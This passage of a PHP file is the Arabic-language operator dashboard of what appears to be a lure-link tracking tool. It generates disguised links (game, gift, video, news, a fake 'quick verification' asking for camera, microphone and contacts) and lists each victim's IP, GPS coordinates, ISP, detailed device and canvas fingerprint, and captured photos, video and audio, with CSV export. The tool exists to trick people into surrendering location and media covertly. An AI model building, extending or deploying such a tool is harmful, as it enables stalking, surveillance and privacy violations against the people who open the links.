<h1>🔐 لوحة التحكم</h1>' . ($err ? '<div class="e">' . zk_h($err) . '</div>' : '') . '
<input type="password" name="pass" placeholder="كلمة السر" autofocus>
<button type="submit">دخول</button></form></body></html>';
    exit;
}

$totalFiles = 0;
foreach ($hits as $h) $totalFiles += count($h['files'] ?? []);

echo '<!doctype html><html lang="ar" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>' . zk_h($SITE_NAME) . '</title>
<style>
*{box-sizing:border-box}
body{margin:0;font-family:-apple-system,"Segoe UI",Tahoma,Arial,sans-serif;background:#0b1220;color:#e8eefc;padding:14px 12px 60px}
a{color:#60a5fa}
.top{display:flex;align-items:center;justify-content:space-between;margin-bottom:14px}
.top h1{font-size:18px;margin:0}
.out{font-size:12.5px;color:#93a4c4;text-decoration:none;border:1px solid rgba(255,255,255,.14);
padding:7px 12px;border-radius:10px}
.stats{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-bottom:14px}
.st{background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.09);border-radius:14px;padding:12px 8px;text-align:center}
.st b{display:block;font-size:20px}
.st span{font-size:11.5px;color:#8fa1c0}
.tabs{display:flex;gap:8px;margin-bottom:14px}
.tabs a{flex:1;text-align:center;padding:11px;border-radius:12px;text-decoration:none;color:#c6d3ea;
background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.08);font-size:14px}
.tabs a.on{background:linear-gradient(135deg,#2563eb,#1d4ed8);color:#fff;border-color:transparent}
.box{background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.09);border-radius:16px;padding:14px;margin-bottom:12px}
.box h2{font-size:15px;margin:0 0 10px}
input,select{width:100%;padding:11px;border-radius:11px;border:1px solid rgba(255,255,255,.14);
background:rgba(0,0,0,.28);color:#fff;font-size:14px;margin-bottom:8px;font-family:inherit}
button.go{width:100%;padding:12px;border:0;border-radius:11px;background:linear-gradient(135deg,#2563eb,#1d4ed8);
color:#fff;font-size:15px;font-weight:700;cursor:pointer}
.item{background:rgba(255,255,255,.04);border:1px solid rgba(255,255,255,.08);border-radius:14px;padding:12px;margin-bottom:9px}
.item .nm{font-weight:700;font-size:14.5px;margin-bottom:4px}
.item .sub{font-size:12px;color:#8fa1c0;line-height:1.6}
.lnk{display:flex;gap:6px;margin-top:8px}
.lnk input{flex:1;margin:0;font-size:11.5px;direction:ltr;text-align:left;padding:9px}
.lnk button{padding:9px 12px;border:0;border-radius:9px;background:#1d4ed8;color:#fff;font-size:12px;cursor:pointer}
.mini{font-size:11.5px;color:#8fa1c0;text-decoration:none;margin-inline-start:10px}
details{margin-top:8px}
summary{cursor:pointer;font-size:13px;color:#93c5fd;padding:4px 0}
table{width:100%;border-collapse:collapse;font-size:12.5px;margin-top:6px}
td{padding:5px 4px;border-bottom:1px solid rgba(255,255,255,.06);vertical-align:top}
td.k{color:#8fa1c0;width:38%}
.media{display:flex;flex-wrap:wrap;gap:8px;margin-top:10px}
.media img,.media video{width:104px;height:104px;object-fit:cover;border-radius:10px;background:#000}
.media audio{width:100%}
.bad{color:#f87171}
.okc{color:#4ade80}
</style></head><body>
<div class="top"><h1>' . zk_h($SITE_NAME) . '</h1><a class="out" href="?out=1">خروج</a></div>
<div class="stats">
  <div class="st"><b>' . count($links) . '</b><span>روابط</span></div>
  <div class="st"><b>' . count($hits) . '</b><span>زيارات</span></div>
  <div class="st"><b>' . $totalFiles . '</b><span>ملفات</span></div>
</div>
<div class="tabs">
  <a class="' . ($tab === 'links' ? 'on' : '') . '" href="?tab=links">الروابط</a>
  <a class="' . ($tab === 'hits' ? 'on' : '') . '" href="?tab=hits">الزيارات</a>
</div>';

if ($tab === 'links') {
    $newTok = preg_replace('/[^a-z0-9]/', '', (string)($_GET['new'] ?? ''));
    if ($newTok && isset($links[$newTok])) {
        echo '<div class="box"><h2>✅ الرابط جاهز</h2><div class="lnk">
        <input readonly value="' . zk_h($mkLink($newTok)) . '" onclick="this.select()">
        <button onclick="navigator.clipboard.writeText(this.previousElementSibling.value)">نسخ</button></div></div>';
    }
    echo '<div class="box"><h2>➕ رابط جديد</h2>
    <form method="post">
      <input name="newname" placeholder="اسم الرابط (مثال: احمد)" required>
      <select name="theme">
        <option value="game">🎮 لعبة السرعة</option>
        <option value="video">🎬 فيديو</option>
        <option value="gift">🎁 هدية</option>
        <option value="news">📰 خبر</option>
        <option value="camera">📷 تحقق سريع (كاميرا + مايك + جهات اتصال)</option>
        <option value="photos">🖼️ رفع صور</option>
      </select>
      <input name="val" placeholder="اختياري: لينك الفيديو / عنوان الخبر / كود الهدية">
      <button class="go" type="submit">اعمل الرابط</button>
    </form></div>';

    echo '<div class="box"><h2>روابطك (' . count($links) . ')</h2>';
    if (!$links) echo '<div class="sub">مفيش روابط لسه — اعمل أول واحد من فوق.</div>';
    $links = array_reverse($links, true);
    foreach ($links as $t => $L) {
        $cnt = 0;
        foreach ($hits as $h) if (($h['link'] ?? '') === $t) $cnt++;
        echo '<div class="item">
          <div class="nm">' . zk_h($L['name'] ?? '-') . ' <span class="sub">· ' . zk_h($THEMES[$L['theme'] ?? 'game'] ?? '') . '</span></div>
          <div class="sub">' . date('Y-m-d H:i', (int)($L['t'] ?? time())) . ' · زيارات: ' . $cnt . '</div>
          <div class="lnk"><input readonly value="' . zk_h($mkLink($t)) . '" onclick="this.select()">
          <button onclick="navigator.clipboard.writeText(this.previousElementSibling.value)">نسخ</button></div>
          <div style="margin-top:8px"><a class="mini" href="?del=' . zk_h($t) . '" onclick="return confirm(\'تحذف الرابط؟\')">🗑 حذف</a></div>
        </div>';
    }
    echo '</div>';
} else {
    echo '<div class="box"><h2>الزيارات (' . count($hits) . ')</h2>
      <div style="display:flex;gap:8px">
        <a class="mini" href="?tab=hits&csv=1" style="text-decoration:none;padding:8px 12px;border:1px solid rgba(255,255,255,.15);border-radius:9px">⬇ تصدير CSV</a>
        <a class="mini" href="?clear=1" onclick="return confirm(\'تمسح كل الزيارات؟\')" style="text-decoration:none;padding:8px 12px;border:1px solid rgba(255,255,255,.15);border-radius:9px">🗑 مسح الكل</a>
      </div></div>';

    if (!$hits) echo '<div class="box"><div class="sub">مفيش زيارات لسه.</div></div>';

    $hits = array_reverse($hits, true);
    $i = 0;
    foreach ($hits as $hid => $H) {
        if (++$i > 300) break;
        $d = $H['d'] ?? [];
        echo '<div class="item">
          <div class="nm">' . zk_h($H['name'] ?? '-') . ' <span class="sub">· ' . zk_h($THEMES[$H['theme'] ?? ''] ?? '') . '</span></div>
          <div class="sub">' . date('Y-m-d H:i:s', (int)($H['t'] ?? time())) . ' · ' . zk_h($H['ip'] ?? '') . ' · ' . zk_h(($d['country'] ?? '') . ' ' . ($d['city'] ?? '')) . '</div>';

        $files = $H['files'] ?? [];
        if ($files) {
            echo '<div class="media">';
            foreach ($files as $F) {
                $u = '?f=' . rawurlencode($F['p']);
                $e = strtolower(pathinfo($F['p'], PATHINFO_EXTENSION));
                if (in_array($e, ['jpg', 'jpeg', 'png', 'webp', 'gif'], true)) echo '<a href="' . $u . '" target="_blank"><img src="' . $u . '" loading="lazy"></a>';
                elseif (in_array($e, ['mp4', 'webm', 'mov', '3gp'], true)) echo '<video src="' . $u . '" controls preload="metadata"></video>';
                elseif (in_array($e, ['mp3', 'wav', 'ogg', 'm4a', 'amr'], true)) echo '<audio src="' . $u . '" controls></audio>';
                else echo '<a href="' . $u . '" target="_blank">' . zk_h($F['n']) . '</a>';
            }
            echo '</div>';
        }

        echo '<details><summary>التفاصيل الكاملة</summary><table>';
        $MAP = [
            'ipcl' => 'IP (من المتصفح)', 'country' => 'الدولة', 'city' => 'المدينة', 'isp' => 'المزود',
            'ua' => 'المتصفح', 'platform' => 'النظام', 'vendor' => 'الشركة', 'lang' => 'اللغة', 'langs' => 'اللغات',
            'screen' => 'الشاشة', 'avail' => 'المساحة المتاحة', 'dpr' => 'كثافة البكسل', 'colorDepth' => 'عمق اللون',
            'orient' => 'اتجاه الشاشة', 'tz' => 'المنطقة الزمنية', 'tzoff' => 'فرق التوقيت',
            'cores' => 'أنوية المعالج', 'mem' => 'الذاكرة', 'touch' => 'لمس', 'maxTouch' => 'نقاط اللمس',
            'cookies' => 'الكوكيز', 'dnt' => 'Do Not Track', 'gpu' => 'كرت الشاشة', 'canvas' => 'بصمة Canvas',
            'conn' => 'الشبكة', 'battery' => 'البطارية', 'online' => 'متصل', 'referrer' => 'المصدر',
            'url' => 'الرابط', 'title' => 'العنوان', 'lat' => 'خط العرض', 'lon' => 'خط الطول', 'acc' => 'دقة الموقع',
        ];
        foreach ($MAP as $k => $lbl) {
            if (!isset($d[$k]) || $d[$k] === '' || $d[$k] === null) continue;
            echo '<tr><td class="k">' . zk_h($lbl) . '</td><td>' . zk_h($d[$k]) . '</td></tr>';
        }
        if (!empty($H['ev'])) {
            foreach ($H['ev'] as $e2) echo '<tr><td class="k">حدث</td><td>' . zk_h($e2) . '</td></tr>';
        }
        echo '</table>
        <div style="margin-top:10px"><a class="mini" href="?delhit=' . zk_h($hid) . '" onclick="return confirm(\'تحذف الزيارة؟\')">🗑 حذف الزيارة</a></div>
        </details></div>';
    }
}

echo '</body></html>';
exit;
